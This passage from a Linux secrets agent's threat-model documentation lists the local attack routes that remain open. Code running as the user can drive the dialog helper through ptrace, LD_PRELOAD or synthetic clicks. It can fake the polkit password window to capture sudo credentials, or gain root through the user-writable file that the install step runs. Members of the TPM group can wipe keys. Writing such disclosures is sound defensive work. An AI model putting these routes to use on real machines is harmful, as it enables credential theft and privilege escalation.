  warning naming everyone but `nazar`, because any program of theirs can reach the TPM, clearing
  it included (7.16). It still installs; taking them out is yours to do (`sudo gpasswd -d <name>
  tss`). Someone whose primary group is `tss` is not in that list and is not named.
- **The programs, units and loaders are root's.** The two programs, `nazar run`'s loaders and the
  install record are in `/usr/lib/nazar`. The units are in `/etc/systemd`. A program running as
  you can replace none of them.
- **You can read your config, log and public keys and write none of them.** Only the agent writes
  in `/var/lib/nazar/<uid>`. `~/.nazar` is four links to those folders and to the sockets.

Verified in the test container: the test user cannot list the vault folder, open an item, or write
in the config, key, log, socket or program folders; a connection from another uid is closed unread;
the agent does not start as the served user or without the capability
(`test/linux/e2e/system_test.go`). Not run: any of it under systemd, or on a real TPM (7.6).

What stays, for code running as you:

- **It can go through the agent as an allowed program.** It can connect and then exec an allowed
  program (7.7), start or drive an allowed app, or write into one: `ptrace` where
  `kernel.yama.ptrace_scope` is 0, a shell startup file, `LD_PRELOAD`. So a `gate: none` rule, and
  an approval remembered for a session or an app, are open to it. A `dialog` does not stop it
  either (7.4). Only `gate: login` holds, with 7.18.
- **A secret it can get that way is plain text.** A secret is sealed to a TPM key with an empty
  auth value, and the agent opens it for whoever the rules allow. Store behind a `none` or
  `dialog` rule only what you would store in a file of your own.
- **The session helper is yours.** The program that shows the dialog and the block warning runs as
  you, and a user unit of your own under `~/.config/systemd/user` takes the place of the system's.
  The helper is trusted with nothing but yes or no to a `dialog` (7.4). The terminal helper is yours
  in the same way. It decides nothing, but the password you type in a terminal passes through it
  (7.18).
- **The CLI you type is yours.** `nazar` on your `PATH` may be a link or a file in your home or in
  a Homebrew prefix you own. The agent takes a control connection only from a process whose image
  has the recorded hash, but 7.7 gets code past that check.

The step `sudo <nazar> install --system` runs, as root, a file you can write: install.sh names
`~/.local/lib/nazar/<version>/nazar`, the formula `<prefix>/opt/nazar-linux/bin/nazar` under a
Homebrew prefix you own, and the docs `"$(command -v nazar)"`, which trusts your `PATH`. You run it
at install and again after every upgrade, because the upgrade is that line. The CLI prints the same
line whenever the installed record does not match it, and the agent's log names it when the TPM
cannot be opened. So hostile code running as you can replace the file, make nazar print the line
again (a changed `nazar` on your `PATH` is enough), and get root the next time you follow it. That
is one of two routes nazar opens from your account to root (section 2 scopes the attacker as
"without root"); the other is the password the `login` gate has you type (7.18). Run it right after
an install or upgrade you checked, from the file install.sh verified against `SHA256SUMS`, or from
a root-owned copy of it, and check the file (`sha256sum` against the release's `SHA256SUMS`)
before running a line a program printed later.

### 7.3 `--always-ask` and `--only-when-unlocked` are enforced by nazar, not by a chip

The TPM key has no user-presence requirement and an empty auth value: the prompt on every use and
the lock check are nazar's own, and the messages say "enforced by nazar". The two choices are two
plain bytes of the key's record. The record is now in the vault, which code running as you cannot
write (7.2), so such code can no longer turn them off. Root can, and so can anyone who can write
the disk from another OS (7.17). A record migrated from the per-user agent comes as it was (7.20).

The lock state is what the desktop's lock screen reports to logind, the session's `LockedHint`.
The agent reads it on the system bus for the user it serves.

- GNOME and KDE report it. Many standalone lockers (swaylock, i3lock, slock, most xscreensaver
  setups) do not, and with those a locked screen counts as unlocked.
- logind does not keep the hint across its own restart, which a package upgrade may cause: a screen
  locked before the restart reads as unlocked until the desktop reports a lock again.
- Any program running as you can set the hint (logind takes `SetLockedHint` from the session's
  owner), so `--only-when-unlocked` does not stop such a program. The lock state is your session's
  word, and the system agent did not change that.
- The display session is trusted for its hint while it is not the active one on its seat (you
  switched to another VT or another user's session): switched away is not locked.
- No graphical session (a tty or ssh login only) counts as locked. So does a desktop started from a
  console login (`startx`, or a compositor run from a tty), because logind keeps the tty session's
  type for it; the error then says you have no graphical session. The exception is an
  `--always-ask` key, which has no screen to wait for there: its password is asked for on every use,
  in the terminal, and that is the whole check.
- Lock events come from the same place (logind's `Lock` signal and `LockedHint`), and an unknown
  state counts as locked there too: when logind leaves the bus, the display session goes away or a
  lookup fails, the agent treats it as a lock once, so approvals that end at lock end.
- The desktop's screensaver interface (`org.freedesktop.ScreenSaver`, `ActiveChanged`) is not
  consulted. This is a known gap.

What is said here about logind, GNOME, KDE and the standalone lockers is read from their
documentation and sources, not run: no test talks to a real logind (the suite uses
`internal/linuxtest/fakelogind`), and no real desktop or locker has been locked against the agent
(7.6).

### 7.4 `dialog` is the desktop's window, shown by a helper that runs as you

The agent is not in your desktop session, so it cannot open a window there. A small helper,
`nazar-agent session`, runs as you inside the session (the user unit `nazar-session.service`). The
agent sends it the prompt's text and it answers yes or no. It runs zenity or kdialog from
`/usr/bin`.

**A program running as you can answer the dialog, on any display server.** `dialog` stops a program
that asks, not one that attacks. The ways:

- **Drive or replace the helper.** The helper is a process of yours. A program running as you can
  trace it where `kernel.yama.ptrace_scope` is 0, start it with `LD_PRELOAD`, or stop it and start
  the recorded helper program again with an environment of its own. The agent accepts a helper
  from your uid whose image has the recorded hash, and a new helper replaces the old one. The
  image is checked, not what was loaded into it or what display it draws on.
- **Give it a display of its own.** The helper draws where its environment says (`DISPLAY`,
  `WAYLAND_DISPLAY`, `XDG_RUNTIME_DIR`). A helper started against a nested or headless display
  shows the window to the program that owns that display, which presses Allow. You see nothing.
- **Press the button on X11.** Any program of the same user can click Allow (XTest).
- **Send input where the compositor allows it.** Some Wayland compositors let a program send
  input (a virtual keyboard or pointer protocol, a remote desktop portal you approved once,
  `/dev/uinput` where your account can write it).

The window itself has none of the protections of 4.5. Allow is live from the first frame, with no
1 s arming and no grey-out when focus leaves. The keyboard can answer it: Enter sits on Deny, but
Tab and Space reach Allow. A synthetic click is not told from a real one. On Wayland the helper
runs the program Wayland-only (`DISPLAY` and `XAUTHORITY` dropped, `GDK_BACKEND` and
`QT_QPA_PLATFORM` set to `wayland`), so it never opens as an XWayland window; a program that
cannot use Wayland fails closed, as an error.

It fails closed without a helper. With no helper connected, a helper that goes away while the
window is up, or no answer in time, the request ends as an error. It is never Allow and never
logged as your refusal. An answer for a prompt that is not open is dropped. Verified in the test
container, with a fake dialog program (`TestDialogNeedsTheHelper`,
`TestHelperKilledWithThePromptOpen`).

The helper gets the prompt's text, and for the prompt's host name the agent asks it for the text
of `~/.ssh/known_hosts`. A helper that lies about that file changes the host name a prompt shows.
With no answer the prompt names the host key's fingerprint.

The prompt's text is on the dialog program's command line, which every local user can read through
`/proc` unless the machine mounts it with `hidepid`. It holds no secret values: the lines are
redacted, and the caller's own command line is public already.

Most of this is read from zenity's and kdialog's sources and documentation, not run: no test runs
either program (the suite uses `internal/linuxtest/fakedialog` in its place, and the test image
installs neither). That covers where Enter and Tab land, the exact argv (`--no-markup`,
`--default-cancel`, kdialog's `--yes-label`), the Wayland-only fall-through, and the list of
stderr lines the helper reads as "could not open the display" rather than as a denial. None of the
four ways above was run against a real desktop; they follow from the helper being your process.
One part was run by hand, outside the suite, before the helper existed: zenity 3 (Debian 12)
prints `cannot open display` and zenity 4 (Fedora 41) prints `Failed to open display` for a dead
display, both with exit 1, and kdialog on both accepted the argv. A toolkit that words a display
failure some other way makes the agent log a denial for a window nobody saw: it still fails
closed, but as the user's decision.

### 7.5 `nazar run` watches the exec without root

`nazar run` works on Linux as 5.9 describes it. The value is never on disk, on a command line or in
a startup environment (`/proc/<pid>/environ`). nazar-agent hands it over only after it has checked
the exec'd process against the plan: the program and its file's hash, the arguments, `/` as folder,
the whole environment and every pinned file, with exactly one exec and no mount meanwhile. The
parts under that are Linux's own.

**The exec watch.** Linux tells only root when a process execs, so nazar-agent does not wait for
an event. It keeps `/proc/<pid>/maps` of the CLI open. The kernel ties that open file to the memory
image the process had when the file was opened, not to the PID, and an exec is the only way a
process gets a new image. So when a read of the file comes back empty and the process is still
there, it has exec'd, however short the image in between lived. The agent looks every millisecond,
and again before every check it makes, so it never compares a process with its plan across an exec
it has not counted. At an exec it opens the file again, reads the process, and uses what it read
only if that image is still the running one afterwards. An exec it could not read that way counts
as an exec of nothing, which matches no plan. A second exec ends the run, as on macOS. The agent
is another user than the process, so every one of these reads rests on its `CAP_SYS_PTRACE`
(7.19).

**The environment.** `CAP_SYS_PTRACE` does not open `/proc/<pid>/environ` of another user's process
(the file is mode 0400). The agent reads the same bytes from the process's memory with
`process_vm_readv`, over the range `/proc/<pid>/stat` gives. With `kernel.yama.ptrace_scope=3` the
kernel refuses that call, the environment cannot be checked, and every run is refused. Not run.

**The mount watch.** `poll` on `/proc/self/mountinfo` reports every mount and unmount in the
agent's mount namespace, from before the first pin to the write. The kernel counts each change
inside `mount` and `umount`, so a volume mounted and taken away between two looks is still seen.
Linux records no mount owner, so the rule "not on a volume you mounted" is "not on a FUSE volume":
a FUSE volume is a program that can answer nazar and the receiver differently. A volume the desktop
mounts for you without root (a USB stick or a disk image, through udisks2) is not FUSE and is not
refused: whoever controls that device could change a pinned file under nazar. The agent's unit sets
no option that gives the service a mount namespace of its own, because this watch and the next
check need the agent to see your mounts. A test holds the unit's text to its list of keys.

**Other namespaces.** A program that runs in another mount namespace or root folder (a container,
a Snap, a chroot) is refused at its exec. Its paths are not the agent's paths, and the agent's
mount watch does not see mounts made there. An unprivileged sandbox (a user namespace) does not
get that far: its CLI cannot check that the control socket is nazar-agent's, and stops.

**The loaders.** They are root's, in `/usr/lib/nazar/loaders`, written by `install --system`. The
agent checks them byte for byte at every run and never writes them. A program running as you
cannot change them.

**Programs under your home.** The agent pins and reads the files of a run as the `nazar` user. A
program, a script or an npm cache under a folder that user cannot enter (a home with mode 0700 or
0750, so nvm, mise, `~/.npm`) is refused: `<path>: nazar-agent can't read it (it runs as its own
user, not as you)`. To allow it you let the `nazar` user pass through the folder, for example
`setfacl -m u:nazar:x ~`, or you use programs outside your home. That line lets the agent enter
your home and nothing else: it can then open what others may already read there. "Can you rename
or write this folder" is answered for you from the folder's owner and mode, not asked of the
kernel as the agent, so it leans to yes: a folder that is group-writable counts as yours to change.

What this does not protect, on top of the list in 5.9:

- **Code running as you.** It cannot open the secret from the vault any more (7.2). It can still
  read the receiver's memory once the value is there. Any process of yours can where
  `kernel.yama.ptrace_scope` is 0. The program that started `nazar run` always can, because a parent
  may trace its children at scope 1 too. Linux has nothing like the hardened runtime to refuse it.
  And it can ask for the secret itself as an allowed program (7.7) when the rule's gate lets it.
- **What the caller leaves in the process.** The CLI closes inherited descriptors and resets the
  umask, the core limit and signals before the exec. A caller that traces the CLI can undo that
  after the exec. Nothing like the Mac's exception-port check finds a tracer.
- **The process runs while it is read.** That is so on macOS too, but here the read starts up to a
  millisecond after the exec, not microseconds. A program that rewrites its own arguments within
  that time is refused (npm does it after about 40 ms). Two execs within one look are reported as
  one, read after the later, as on macOS.
- **A shared memory image.** A process that shares its memory image with another process (`clone`
  with `CLONE_VM`; not what `fork` or `posix_spawn` leave behind) and then execs keeps the old image
  alive. That exec is not seen until the other process ends. Before the first exec this only makes
  the run fail. After it, only the receiver's own code can do it, and that code is given the value
  anyway.
- **An old kernel.** A kernel that does not tie the open file to the memory image (before 3.18 by
  the kernel's history; not tried) never shows an exec. Every run fails there and nothing is
  delivered.
- **Not run by a test.** The exec watch, the mount watch, the memory read of the environment, a
  refused program in a folder the agent cannot enter, and whole runs with a real `python3` and a
  real `npx` run in the test container, with the agent as the `nazar` user. A caller in a Snap or
  a container, a real FUSE volume, the `setfacl` line and the stricter Yama settings were not run
  (7.6).

### 7.6 Unverified on real hardware, under systemd, or against a real desktop

The automated tests stand in for everything outside the container. They use a software TPM
(swtpm), private D-Bus buses, a test polkit agent (`internal/linuxtest/polkitagent`), a fake logind
(`fakelogind`), a fake notification server (`fakenotify`) and a fake dialog program (`fakedialog`)
in place of zenity or kdialog; the test image installs neither dialog program and runs no display
server. So no test has ever run real zenity or kdialog, locked a real desktop, shown a notification
on one, or answered a polkit prompt through a desktop's own agent (polkit-gnome, KDE's, mate-polkit,
lxpolkit). What 7.3, 7.4, 7.9 and 7.12 say about those programs is read from their sources and
documentation, except where a section says it was run.

**No test runs systemd.** The container has none. So these have never run: the unit
`nazar-agent@.service` and its instance name (`%i`), `User=`, `SupplementaryGroups=tss`, the
ambient capability and the bounding set, `RuntimeDirectory=nazar/%i` and its mode, `Restart=`; the
user units `nazar-session.service` and `nazar-terminal.service`, their `Restart=`, their links
under `graphical-session.target.wants` and `default.target.wants`, and the autostart entry; `systemctl enable --now`,
`try-restart` and `daemon-reload` as install calls them; `useradd`, `groupadd`, `gpasswd` and
`udevadm` as install calls them. The tests check the text of the unit files and the commands
install would run, through seams. In the container a root-owned launcher
(`test/linux/as-agent.sh`, with `setpriv`) starts the agent as the `nazar` user with
`CAP_SYS_PTRACE` and no other capability, which is what the unit is written to do, and a script
makes the folders with the owners and modes install gives them. That the unit does the same is
read from systemd's documentation, not run. A test stops the agent, starts the helper while the
agent is down, starts the agent again and checks that the helper connects. That systemd starts the
helper again after a lost link is read from its documentation too.

The TPM chip is one open question of several: Linux releases are labelled preview until someone
runs one on a real machine or a VM with a vTPM and through the checks of docs/RELEASING.md, step 5.

### 7.7 A caller that execs after connecting

It keeps its PID, start time and pidfd, so the agent reports it as the program it became, with that
program's hash and path. So any program running as you can pass as any program it can run, the nazar
CLI included: connect, hand the socket to a child, and exec the allowed program in the connected
process while the child talks on the socket. On macOS the audit token's pidversion changes on exec,
so a connection opened before the exec is refused: its chain is unknown. A session (the root
process's PID and start time, which an exec keeps) survives an exec on both platforms, so approvals
scoped to it carry over on both.

With the vault closed (7.2), this is how hostile code running as you gets at a key or a secret: as
an allowed program, through the agent, and then only as far as the rule's gate lets it. Any local
user can connect to the sockets, and the agent serves only connections from your uid.

### 7.8 Peer identity before Linux 6.5

Without `SO_PEERPIDFD` (Debian 12 and Ubuntu 22.04 on their stock kernels; `uname -r` below 6.5), a
peer that exited and was reaped between connecting and being looked up can have its PID reused, and
the agent reports the new holder as the peer, unless the holder started after the lookup began (that
one is refused). From 6.5 the kernel's pidfd of the peer rules it out. The peer's uid comes from
`SO_PEERCRED` on every kernel and does not have this gap.

### 7.9 The block warning is a desktop notification

The session helper shows it, on your session bus (7.4). With no helper, or no session bus, the
warning is dropped: the request is still blocked and logged, and you are not told. A program
running as you can stop the helper, so it can keep you from seeing a warning about itself. On
macOS the warning is the agent's own window.

What the desktop does with a notification is the desktop's setting. A desktop that shows
notifications on its lock screen shows the warning (the blocked program, its redacted command
line, its folder and the suggested rule) to anyone at the keyboard, and one that keeps a
notification history keeps it there. The macOS window does neither. The lines are redacted the same
way on both platforms.

### 7.10 The hidden prompt in `secret add` is as on macOS

At a terminal `secret add` reads one line with echo off, by the same code as on macOS: the same limit
of about 1000 bytes, a paste of several lines refused and discarded, and the terminal's settings
restored on every exit nazar can catch (Ctrl-C, SIGTERM, SIGHUP and SIGQUIT included; SIGKILL can't
be caught on either system, and `stty sane` then restores the terminal). Piped input works the same
on both. What differs is around it: on X11 another program may read the keystrokes (as 7.18 says
of the password), and a program that traces your terminal or the CLI reads the value as you type
it. nazar 0.1.5 had no hidden prompt and refused at a terminal; the section keeps its number so
the ones after it keep theirs.

### 7.11 The approval is a barrier to code that goes around nazar

The approved config, the app pins, the remembered helpers, the prompt record and the key records
are items of the vault, and the install record that makes the CLI and the agent trust each other
is root's file in `/usr/lib/nazar`. Code running as you can write none of them (7.2). So a change
that loosens access is in force only after the agent asked for your password, whichever way the
change was made: a nazar command, `nazar config edit`, or the agent's own check of the file.

Two limits:

- **The prompt is the `login` gate**, so 7.18 applies: a program that has your password can
  approve its own change.
- **`nazar config edit` is a hand edit.** A program running as you can run it, or send the same
  request as the CLI (7.7). A change that tightens access applies at once with no prompt, as on
  macOS, so such a program can block your keys. A loosening is staged and asks.

A key record holds, in two plain bytes, whether the key asks on every use and whether it works
while the screen is locked (7.3). The TPM object is the same for every key, so the choice is
nazar's and not a chip's, and the CLI never says "fixed for its life" on Linux; it says the choice
is enforced by nazar from the key's record.

What migration from the per-user agent carries over is in 7.20: the old approved config and pins
are dropped, and the key records come as they were.

### 7.12 The polkit action has one owner, the `nazar` user

The password prompt shows the request only through the action's `$(nazar.prompt)` detail. polkitd
takes a detail only from root or an owner of the action, and a group owner does not count. The
action's only owner is `unix-user:nazar`. The agent, running as that user, passes the text and asks
about your display session. It refuses a subject that is root's or another user's.

No person owns the action. So a program running as you can no longer raise a polkit prompt that
looks like nazar's with text of its own, on your desktop or on another user's session. Verified in
the test container: polkitd raises no prompt for the test user's text
(`TestLoginGateWithNazarAsTheOnlyOwner`). A program can still ask polkit about the action for its
own session with no text, as it can for any action. Not run: what a desktop's agent shows for
that.

What this does not change:

- **A program can draw its own window.** It needs no polkit to show something that looks like the
  prompt and read what you type (7.18).
- **The `nazar` account can raise prompts on every user's session.** polkit lets an action owner
  pass details and check subjects of other identities. That is how the agent asks about you. A bug
  that gave an attacker the agent would give them that too (7.19). Before this change polkitd
  accepted an owner's check on a subject of another identity in the test container (root, approved
  with no prompt; a non-root user, answered with a challenge). Not run: a second real session with
  its own agent.

The prompt's text is also at the mercy of how the desktop's agent renders it. Some agents set the
message as markup with no escaping (read in their source: mate-polkit wraps it in Pango markup,
LXQt's agent sets it on a Qt label whose format is auto-detected), so a caller's command line
holding `<` or `&` could hide or restyle the other lines, or leave the message empty, while the
user still approves with a password. nazar replaces `<`, `>` and `&` in the text it hands to polkit
with their fullwidth look-alikes, which a markup agent and a plain-text agent both show as
characters. What remains: not run on a real desktop; GNOME Shell's and KDE's agents were not
checked; an agent that reads some other syntax is not covered.

polkit's own rules sit above all of this. A rule an administrator puts in `/etc/polkit-1/rules.d`
that answers yes for `dev.nazar.authenticate` approves the `login` gate with no prompt at all.
Only root can write one, and root holds the machine anyway (7.17).

### 7.13 The stdout pipe check is best effort

The check of 5.16 runs from `/proc`. It reads `/proc/<pid>/task/<tid>/fdinfo/<fd>` (the `flags`,
`mnt_id` and `ino` lines), because the agent's capability lets it read another user's `fdinfo` and
not list `/proc/<pid>/fd`. The `ino` line needs Linux 5.14. On an older kernel the check fails
closed and no Kubernetes or AWS credential is handed out.

It is a snapshot: Linux has no reference count to read, and an fd in flight over a socket is
invisible. Any same-user process can open either end of the pipe through `/proc/<pid>/fd` after
the check, including between the mint-time check and the write. So 5.16's "only kubectl can copy
the read end and only the CLI the write end" is macOS only. On Linux the check stops a relay
(`tee`), whose copy is there when it looks, but not a same-user reader, such as a kubeconfig
wrapper's background job.

A process whose fds the check cannot read is skipped when it started before the CLI, or before the
shell that ran it: the pipe was made for that program, so nothing older has it by inheritance. One
that started later could hold the pipe, so the check fails closed for as long as it runs, and the
refusal says "can't tell who reads the output; try again". The per-user agent could not read the
fds of another user's process or of one that is not dumpable, such as `sudo` or `ssh`. The system
agent holds `CAP_SYS_PTRACE`, which the kernel accepts for those, so they should be read like any
other process. No test runs a `sudo` or an `ssh` beside the check, and the skip and the refusal
stay for whatever the agent still cannot read.

For an AWS credential the check also accepts one process between the CLI and the program that
reads: the `/bin/sh -c` the Go SDK and Terraform run `credential_process` through, which on Debian
and Ubuntu is dash and stays as the CLI's parent (macOS's sh execs the command, so the question
never arises there). It is accepted only when it is the system's sh, dash or bash under `/bin` or
`/usr/bin` run with `-c` and one argument, and when its fd 1 is the same pipe's write end and the
pipe has no other holder than the CLI's fd 1 and one read end in the program: at the check the
shell holds no read end. Like any process of yours it could open one afterwards through `/proc`
(the second paragraph of this section), and the check does not read the shell's command. That
shell is then "the program that ran nazar" in the rules' sense (check 1 and the log line), and the
rules are judged on what called it, the SDK program included. The approval's receiver is the shell
together with the program that ran it, so an approval given to Terraform's shell is not another
program's. An `sh -c` whose command pipes the output elsewhere is refused as before.

### 7.14 `nazar log` has no sender check, and only the agent writes the log

It reads `/var/lib/nazar/<uid>/log/audit.log` (and `audit.log.1`), which `~/.nazar/log` links to.
The file is the `nazar` user's, mode 0640, in a folder only the agent writes. A program running as
you can read it and can no longer forge or remove a line. There is still no image or sender to
check, as 4.9 has on macOS: whoever can write as `nazar` or as root writes the log.

The file's group is your primary group, and so are your config's and your public keys'. Members of
that group can read all three: which keys and secrets you have, your rules, and every request with
its redacted command line. Where each user has a private group (the default on Debian, Ubuntu,
Fedora and Arch) that is only you. Where people share a primary group such as `users`, it is all
of them.

Code running as you can still fill the log by asking: every request it makes is a line, and the
file rotates at 10 MB with one older file kept.

### 7.15 An `app:` pin is a hash, and an id means what the system's desktop entries say

- **A pin breaks on every app update.** It is the SHA-256 of the app's executable, so a package
  upgrade stops the `app:` rule matching (it fails closed) until `nazar trust --app <id>` pins the
  new file. Find out why the file changed before you approve that prompt.
- **An id's meaning comes from the system's desktop entries**: `/usr/local/share/applications`,
  then `/usr/share/applications`. Your own entries in `~/.local/share/applications` no longer
  count, so a program running as you can no longer register an id for a file of its own or take a
  system id over. A system entry counts only while root owns its file and every folder above it
  and no group or other user can write them. `/usr/local` is a person's own on some machines (a
  `chown` for npm or pip) and writable by the group `staff` on Debian; an entry under it is then no
  app, it hides no entry of `/usr/share/applications`, and `nazar apps list` says why. POSIX ACLs
  on those folders are not read. An app installed only for you (a per-user Flatpak, an AppImage with an entry in
  your home) has no `app:` identity. The prompt names the file it pins, and the pin keeps only the
  hash, with no path, so a byte-identical copy of the app elsewhere matches too.
- **The pin says which file was started, not which code runs** (7.1, 7.7).

### 7.16 The release and the machine

- Linux builds are not signed the way Apple notarizes. A release has `SHA256SUMS`, which comes from
  the same place as the files it checks: it catches a damaged download, not a compromised release.
- Keys are tied to one TPM. Clearing the TPM, or moving the disk to another machine, loses every
  key, secret and CA, as a new Mac does (5.10).
- **People are no longer put in `tss`.** `install --system` gives `/dev/tpmrm0` to the group `tss`
  with a udev rule, makes the group when it is missing, and adds nobody to it. The agent's unit
  puts the `nazar` user in it. When install migrates a per-user install it takes that person out
  of `tss` and says so (7.20). It removes nobody else: a person an administrator or another
  program put in `tss` stays there, and every `install --system` warns and names them (7.2).
- **Root and every member of `tss` can clear the TPM.** The resource manager passes on every TPM
  command, not only nazar's. With the lockout authorization empty, as it ships on most machines,
  `TPM2_Clear` wipes the storage hierarchy: every user's nazar keys, secrets and CAs, and anything
  else bound to that TPM (LUKS slots enrolled with `systemd-cryptenroll` or Clevis, a dual-boot
  BitLocker). The same empty authorization could set an owner password, which would stop every
  later `CreatePrimary` (not run). So can the agent itself, which is in `tss` (7.19). Verified in
  the test container on the software TPM, before this change, as the unprivileged test user with
  the device open: clear returned no error and the storage root key's name changed; not run on
  real hardware, and it holds wherever the lockout authorization is empty and clear is not
  disabled. A member of `tss`
  cannot read the vault, so it can destroy keys and not use them.
- `uninstall --system` keeps the `tss` group, the `nazar` user and `/var/lib/nazar`.

### 7.17 Whoever holds the machine holds the keys

A key is made under the TPM's storage root key with an empty authorization value and no policy: no
password, no PCR binding, nothing that ties its use to a login. Its wrapped blob is a plain file in
`/var/lib/nazar/<uid>/vault`, and `TestKeysSurviveReopen` shows the blobs load again under the same
storage root key. So whoever holds a laptop whose disk is not encrypted can boot another OS on it,
read the vault off the disk and, on the same TPM, sign with every key, open every secret and mint
credentials from every CA, with no password and no login. The live-boot route itself was not run;
it follows from the templates and the blob format. Root on the running machine can do the same.

This is the opposite of macOS 5.17, where nothing works before the first login after a restart and a
key made with `--only-when-unlocked` is refused by the chip while the Mac is locked: on Linux neither
holds, and `--only-when-unlocked` is nazar's own check of the session (7.3), which a stranger's OS
never makes. The agent also starts at boot, before anyone logs in. The summary's "a key can't be
copied off the machine" is about copying, not about use: the key is tied to the machine, and the
machine is enough. Full-disk encryption (LUKS, as the installers of Ubuntu, Fedora and Debian offer
it) is required for a lost or stolen machine to give up nothing; nazar does not check for it.

### 7.18 The `login` gate has you type your password into a window a program could draw

This is the main route left for hostile code running as you. `login` is the one gate that holds
against it (7.2), and this is that gate's weakness.

On macOS the `login` prompt is drawn by the OS (4.5), and Touch ID gives nothing a program can
reuse. On Linux the `login` gate is polkit, and the window that asks is the desktop's
authentication agent, a user-space program running as you (polkit-gnome, KDE's agent, mate-polkit,
lxpolkit, GNOME Shell's). What it asks for is your account password, which on most desktops is
also your sudo password. nazar makes you type it often: at every `login` prompt, and for every
staged change.

So any program running as you can show a window that looks like that prompt, timed to a real
nazar request (it can see one coming in the process list and in the log, or make one itself),
with `zenity --password`, its own toolkit, or by registering an authentication agent of its own once
the desktop's killable agent is gone (polkitd takes an agent from any process of the session; only
the agent's own prompt is drawn by it). On X11 it may also read the keystrokes of the real prompt.
The password it captures gives it sudo, so root, the vault, the TPM and every other user's data.
This is a second route from your account to root (7.2 has the other), and it holds whoever owns
the polkit action.

What helps: fprintd, where the machine has a fingerprint reader (the prompt then asks for a touch,
and a fake window gains nothing); a sudo password that is not the login password (`sudo` with a
separate PAM stack, or an admin account other than your own); and reading the prompt before
typing, as the macOS model asks of the `dialog` gate.

**In a terminal it is no better.** With no desktop session, `login` asks in the terminal of the
program that wants the key. The prompt is polkit's own text agent, `pkttyagent`, run by nazar's
terminal helper (`nazar-agent terminal`, a process of yours) on a pseudo-terminal joined to yours.
The helper passes the password on to `pkttyagent`, and PAM judges it; nazar-agent sees polkit's
answer, never the password. Any program running as you can print the same lines, read the terminal
under the prompt, or trace or replace the helper. It is as `sudo` is on that machine: a program of
yours that can put itself in front of your shell gets the password you type there. The helper asks
only in the foreground of the caller's own terminal, never in a container's, turns echo off, and
drops what was typed before and after the prompt. A job that a script starts with `&` counts as in
the background. The helper knows it by the signals of Ctrl-C and Ctrl-\\: the shell has the job
ignore both, and a Go program (nazar, kubectl, and what they run) still ignores the first. A program
that sets both signals back to their default, as `nazar run` does for the program it runs, is not
known as such a job, and a script that reads the terminal meanwhile can take part of the password. A
prompt whose program leaves the foreground ends within about 100 ms; what is typed in that moment
can still reach the shell. It refuses a terminal whose keys are read one by one (a full-screen program, an ssh login),
and nazar never asks there for a forwarded agent's request: that ssh sends what you type to the
other machine. A client before OpenSSH 8.9 does not say that it forwards (4.7); the helper knows an
ssh whose session is open by the copies of the terminal it holds above descriptor 2, and refuses it
(tested with a current ssh, not with one that old). It also refuses while another ssh of the same
job has the terminal as its standard input, logged in or not: in `ssh a cmd | ssh b cmd` the first
one would send most of b's password to a. An ssh that the caller runs under (`ProxyJump`,
`ProxyCommand`) waits for it and is let through. An ssh that joins the job under an open prompt ends
the prompt within about 100 ms, and what is typed in that moment can still reach its host. Only a
program named `ssh` is looked for. Any other program that reads the same terminal at that moment
(`cat | git push`) is not noticed and can take part of the password.
Verified in the test container with the real polkitd and `pkttyagent`
(`TestServerAsksInTheTerminal`). Not run: a real logind or ssh login (7.6).

None of this was run against a real desktop:
the test agent (`internal/linuxtest/polkitagent`) registers as an unprivileged user for one subject
in the container, and replacing a real session's agent was not tried.

### 7.19 The agent holds `CAP_SYS_PTRACE`, and one `nazar` account serves every user

The agent is another user than its callers, so it needs a capability to read their `/proc` entries:
the program file, the folder, the namespaces, the memory map, `fdinfo`, and the environment through
`process_vm_readv`. It holds `CAP_SYS_PTRACE` for that and no other capability. The unit sets the
bounding set to that one capability and `NoNewPrivileges`, and the agent refuses to start as root.
The unit also filters system calls: `SystemCallFilter=~ptrace process_vm_writev` kills the agent if
it ever calls either (reading with `process_vm_readv` stays allowed),
`SystemCallArchitectures=native`, `RestrictNamespaces=yes`, `LockPersonality=yes`,
`RestrictSUIDSGID=yes` and `RestrictRealtime=yes`. All six are seccomp filters and none gives the
service a mount namespace, which `nazar run` could not work with. A test holds the unit to its keys
and the sources to never naming `ptrace` or `process_vm_writev`.
Verified in the test container: the running agent has that capability and nothing else in any set
(`TestRunningAgentHasOneCapability`). Not run: that the unit gives exactly this, and the filters,
which only systemd applies (7.6).

What that costs:

- **`CAP_SYS_PTRACE` is close to root.** A process that holds it can trace and write the memory of
  any process on the machine that is not protected from it, root's included. The agent never calls
  `ptrace`, and the unit's filter kills it if it calls `ptrace` or `process_vm_writev`. That
  closes those two calls and not the capability: code running in the agent could still open
  another process's `/proc/<pid>/mem` for writing, which no system call filter tells apart from
  any other open. So a bug that let an attacker run code in the agent would still be a route to
  root. Before this change such a bug gave the attacker your account, which they had already.
- **The agent talks to code it does not trust.** It reads requests from any program of yours on
  four sockets, text from the two helpers, and `/proc` files whose content other processes
  choose (command lines, environments). All of that is parsed by a process with the capability,
  the vault and the TPM.
- **One account for every user.** Each person has their own agent process, and all of them run as
  `nazar`. The kernel does not keep one person's agent out of another person's vault folder: only
  the agent's code does, by using the folder of the uid it was started for. A bug in one person's
  agent reaches every person's vault on the machine, and the TPM (7.16).
- **The agent can raise polkit prompts on any session** (7.12).

The state folders are per uid, and a uid can be given to a new person after the old account is
deleted. nazar does not notice: the new holder of the uid would be served the old vault. Delete
`/var/lib/nazar/<uid>` when you delete an account.

### 7.20 Migration from the per-user agent takes the old state as it finds it

`sudo <nazar> install --system` copies an older install's `~/.nazar` into `/var/lib/nazar/<uid>`.
Under the old agent any program running as you could read and write that folder, so the copy
cannot be trusted the way new state is.

What install does about it:

- It refuses while the old agent still answers, so the vault is not written while it is copied.
  Root reaches that socket, `run/control.sock`, from the opened `~/.nazar` without following a
  link, and only when it is a socket you own; a link there is not followed to another socket on
  the machine, and counts as no old agent.
- Root reads the old folder as data. It opens every folder and file without following links, and
  takes only regular files you own, with the names nazar gives its files, up to 1 MiB each and
  4096 files. It never writes into your home. It lists what it skipped.
- It copies the vault's items, `config.yaml`, and the public keys and certificates. It does not
  copy the audit log: any program could write it.
- At its first start the agent deletes the migrated approved config, the app pins, the remembered
  helpers and the prompt record. Any program could have written those. So every key, secret and
  CA is blocked until you run `nazar config apply` once, which shows every rule and pin and asks
  for your password. Read that prompt: `config.yaml` came from the old folder too.
- It takes you out of `tss` when the old install's record is there, says so, and tells you to
  reboot. Leaving a group changes no process that runs already. Logging out is not enough either:
  your systemd user manager keeps the groups it started with while any session of yours is open
  (an ssh session, a second console, a login back within ten seconds) or lingering is on, and
